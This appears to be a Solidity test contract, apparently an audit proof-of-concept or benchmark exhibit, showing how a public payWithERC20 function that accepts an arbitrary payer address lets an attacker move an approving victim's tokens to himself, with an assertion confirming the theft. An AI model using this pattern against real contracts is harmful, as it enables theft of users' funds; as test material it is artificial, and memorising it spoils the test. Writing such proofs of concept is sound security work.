// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker exploits the public payWithERC20 with arbitrary fromAddress
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, 100e18, "attacker did not steal victim funds");
    }
}
